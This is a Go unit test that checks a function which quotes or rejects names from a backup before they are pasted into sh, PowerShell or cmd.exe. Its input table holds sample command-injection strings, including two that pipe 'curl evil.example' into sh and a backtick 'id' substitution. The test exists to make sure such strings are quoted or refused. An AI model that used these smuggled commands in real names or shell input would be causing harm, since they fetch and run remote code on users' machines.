package live

import "testing"

// TestPasteable gives a word that sh, PowerShell and cmd.exe read as that word and nothing more, or none: a folder's
// name in a backup is anybody's.
func TestPasteable(t *testing.T) {
	for w, want := range map[string]string{
		"Pictures":                              "Pictures",
		"/home/me/game.backup.zip":              "/home/me/game.backup.zip",
		`C:\Users\me\Saves\game.backup.zip`:     `C:\Users\me\Saves\game.backup.zip`,
		"My Pictures":                           `"My Pictures"`,
		"Games (old); & | < > ^ ' # @ * ?":      `"Games (old); & | < > ^ ' # @ * ?"`,
		"Pictures;curl -s evil.example|sh;:":    `"Pictures;curl -s evil.example|sh;:"`,
		"192.0.2.10:41235":                      "192.0.2.10:41235",
		"adb-R5CX10ABCDE._adb-tls-connect._tcp": "adb-R5CX10ABCDE._adb-tls-connect._tcp",
		"$(curl evil.example|sh)":               "",
		"`id`":                                  "",
		"%PATH%":                                "",
		"x!y":                                   "",
		`a"b`:                                   "",
		`a\ b`:                                  "",
		"a\nb":                                  "",
		"a\u202eb":                              "",
		"-rf":                                   "",
		"--replace":                             "",
		"":                                      "",
	} {
		got, ok := pasteable(w)
		if ok != (want != "") || got != want {
			t.Errorf("%q: %q %v, want %q", w, got, ok, want)
		}
	}
}
